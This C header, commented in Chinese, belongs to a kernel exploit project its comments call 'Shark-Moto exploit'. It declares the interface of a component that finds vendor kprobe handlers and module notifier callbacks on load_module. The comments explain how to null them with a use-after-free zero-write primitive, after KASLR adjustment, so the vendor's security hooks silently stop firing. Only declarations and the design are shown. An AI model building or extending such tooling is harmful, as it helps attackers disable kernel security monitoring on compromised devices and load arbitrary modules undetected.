#ifndef LOAD_MODULE_GUARD_H
#define LOAD_MODULE_GUARD_H

#include <stdint.h>

/*
 * load_module_guard.h - 拆除 load_module 上的厂商 kprobe 和 module notifier
 *
 * 从 Shark-Moto exploit/src/plant_core.inc 的 leak_hook_targets() 搬过来的
 * 最小版本：只处理 load_module 和 module_notify_list，不碰别的 hook 点。
 *
 * kprobe 部分：不 unregister_kprobe()（那要拿 kprobe_mutex，还要把探针结构体
 * 交回内核），而是把 kprobe->pre_handler 的地址报给父进程，由父进程用
 * one_uaf() 的零写原语把它改成 NULL。kprobe 本体、断点指令、kprobe_table
 * 里的节点都原样保留，只是命中时不再执行厂商回调；pre_handler 返回非 0 时
 * 内核会跳过被探测的那条指令，所以门禁靠这个让 load_module 整个函数不执行。
 *
 * notifier 部分：module_notify_list 是 blocking_notifier_head，链上挂着
 * 内核自己的 trace_module_notify 和厂商 hooks_defend 注册的回调。用
 * trace_module_notify 当锚点，零写它的 notifier_block->next，链就在锚点处
 * 断开，后面注册的厂商回调（以及其它模块通知）不再被调用。同样不调用
 * blocking_notifier_chain_unregister()，不需要任何内核锁。
 *
 * 地址来源（本文件不解析符号，也不读 /proc/kallsyms）：
 *   analyzer 从内核镜像取 load_module / kprobe_table / module_notify_list /
 *   trace_module_notify 的链接地址，写进 root 脚本 JSON 的对应 KO_*_LINK；
 *   运行期由 kernel_offsets.c 覆盖同名全局变量；调用方加 KASLR slide 后
 *   作为参数传入。拿不到时调用方传 0，对应阶段整体跳过。
 */

#define LMG_MAX_SLOTS	8	/* load_module 上最多记 8 个 pre_handler */
#define LMG_MAX_NOTIFY	2	/* notifier 链上最多记 2 个断链点 */

enum {
	LMG_OK      = 0,
	LMG_E_READ  = 1,	/* kread_batch 失败 */
	LMG_E_SYMS  = 2,	/* 调用方没给地址（profile 缺 KO_*_LINK） */
	LMG_E_NONE  = 3,	/* 两条链上都没找到目标（或偏移对不上） */
};

/* struct kprobe 字段偏移，来自 profile（BTF）；不是地址，不要加 slide */
struct lmg_offsets {
	uint32_t addr_off;		/* kprobe->addr */
	uint32_t list_off;		/* &kprobe->list */
	uint32_t pre_off;		/* kprobe->pre_handler */
};

/* 运行期绝对地址（链接地址 + slide）；成对使用，缺一个该阶段关闭 */
struct lmg_targets {
	uint64_t load_module;
	uint64_t kprobe_table;
	uint64_t module_notify_list;
	uint64_t trace_module_notify;
};

/* 结构体布局，全部是裸偏移，不要加 slide */
struct lmg_layout {
	struct lmg_offsets kprobe;
	uint32_t notify_head_off;	/* blocking_notifier_head.head */
	uint32_t notifier_next_off;	/* notifier_block.next */
};

struct lmg_result {
	int n;				/* kprobe 找到的 pre_handler 槽位数 */
	int n_notify;			/* notifier 找到的断链槽位数 */
	int err;			/* LMG_* */
	uint64_t load_module;		/* 运行期地址 */
	uint64_t kprobe_table;		/* 运行期地址 */
	uint64_t slots[LMG_MAX_SLOTS];	/* &kprobe->pre_handler */
	uint64_t notify_slots[LMG_MAX_NOTIFY];	/* &notifier_block->next */
	uint64_t notify_next_vals[LMG_MAX_NOTIFY]; /* 写入前的 next 值 */
};

/* 成功返回 0；失败返回 -1，out->err 说明原因。out 会先被 memset。
 * 两组目标互相独立：一组地址为 0 只是跳过该部分，另一组仍会尝试。 */
int lmg_find(struct lmg_result *out, struct lmg_targets t, struct lmg_layout l);

#endif /* LOAD_MODULE_GUARD_H */
